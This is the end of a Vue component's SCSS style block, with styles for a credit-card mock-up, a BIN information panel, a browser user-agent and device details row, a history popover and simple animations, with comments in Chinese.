      box-shadow: inset 0 2px 4px rgba(0, 0, 0, 0.2), 0 1px 2px rgba(0, 0, 0, 0.3);
      z-index: 1;

      .chip-inner {
        position: absolute;
        top: 4px;
        left: 4px;
        right: 4px;
        bottom: 4px;
        border: 1px solid rgba(0, 0, 0, 0.15);
        border-radius: 3px;
        background: linear-gradient(145deg, #e6c770 0%, #f9e272 100%);
      }
    }

    // 右侧品牌
    .card-right-brand {
      position: absolute;
      top: 20px;
      right: 20px;
      font-size: 20px;
      font-weight: bold;
      color: #fff;
      z-index: 1;
    }

    // 卡号（加粗+增大字体+更显眼）
    .card-number-display {
      font-family: 'OCR A Std', 'Courier New', monospace;
      font-size: 22px;
      font-weight: 700; /* 加粗 */
      letter-spacing: 4px;
      margin-top: 60px;
      text-align: center;
      color: #fff;
      text-shadow: 0 2px 4px rgba(0, 0, 0, 0.5);
      z-index: 1;
      position: relative;
    }

    // 底部信息
    .card-footer-info {
      display: flex;
      justify-content: space-between;
      margin-top: 20px;
      font-size: 12px;
      z-index: 1;
      position: relative;

      .info-block {
        .label {
          display: block;
          font-size: 9px;
          color: #888;
          margin-bottom: 3px;
        }
        .value {
          font-weight: bold;
          letter-spacing: 1px;
        }
      }
    }

    .inner-shine {
      position: absolute;
      top: -50%;
      left: -50%;
      width: 200%;
      height: 200%;
      background: linear-gradient(45deg, transparent 45%, rgba(255, 255, 255, 0.03) 50%, transparent 55%);
      animation: shine 6s infinite linear;
      z-index: 0;
    }
  }

  // 右侧BIN信息区（规整排版，对齐更美观）
  .bin-info-section {
    flex: none;
    width: 320px;
    display: flex;
    flex-direction: column;
    gap: 12px;
    padding: 10px;
    background: #f8f9fa;
    border-radius: 8px;

    .bin-info-item {
      display: flex;
      gap: 10px;
      padding: 6px 0;
      border-bottom: 1px dashed #e9ecef;
      &:last-child {
        border-bottom: none;
      }

      .bin-label {
        width: 100px;
        color: #666;
        text-align: right;
        font-weight: 500;
        font-size: 13px;
      }
      .bin-value {
        flex: 1;
        color: #333;
        font-weight: 500;
        font-size: 13px;
        word-break: break-all;
      }
    }

    .bin-action {
      margin-top: 10px;
      text-align: center;
      a {
        color: #1890ff;
        text-decoration: underline;
        cursor: pointer;
        font-size: 13px;
        &:hover {
          color: #096dd9;
        }
      }
    }
  }

  // 浏览器UA + 设备详情（规整样式，更美观）
  .device-info-row {
    margin-top: 20px;
    display: flex;
    flex-direction: column;
    gap: 10px;
    padding: 15px 20px;
    background: #f8f9fa;
    border-radius: 8px;

    .info-item {
      display: flex;
      flex-direction: column;
      gap: 4px;

      .info-label {
        display: inline-block;
        width: 100px;
        font-weight: bold;
        color: #666;
        font-size: 13px;
      }
      .info-value {
        color: #333;
        font-size: 12px;
        word-break: break-all;
        background: #fff;
        padding: 8px 10px;
        border-radius: 4px;
        border: 1px solid #e9ecef;
      }
    }
  }
}

// 历史弹窗样式
.history-popover {
  padding: 0 !important;

  .popover-content {
    .popover-title {
      background: #1890ff;
      color: #fff;
      padding: 8px 12px;
      font-weight: bold;
      font-size: 13px;
    }

    .pop-snap-item {
      padding: 10px;
      border-bottom: 1px solid #f0f0f0;

      &:last-child {
        border-bottom: none;
      }

      .snap-time {
        font-size: 11px;
        color: #999;
        margin-bottom: 5px;
      }

      .snap-row {
        font-size: 12px;
        margin-bottom: 3px;
        cursor: pointer;

        .k {
          color: #666;
          margin-right: 5px;
        }

        .v {
          color: #333;
          font-weight: 500;
        }

        &:hover .v {
          color: #1890ff;
          text-decoration: underline;
        }
      }
    }

    .empty-text {
      padding: 20px;
      text-align: center;
      color: #ccc;
      font-size: 12px;
    }
  }
}

// 动画效果
@keyframes shine {
  0% {
    transform: translate(-30%, -30%);
  }

  100% {
    transform: translate(30%, 30%);
  }
}

.staggered-list-enter-active,
.staggered-list-leave-active {
  transition: all 0.5s;
}

.staggered-list-enter,
.staggered-list-leave-to {
  opacity: 0;
  transform: translateX(-30px);
}
</style>
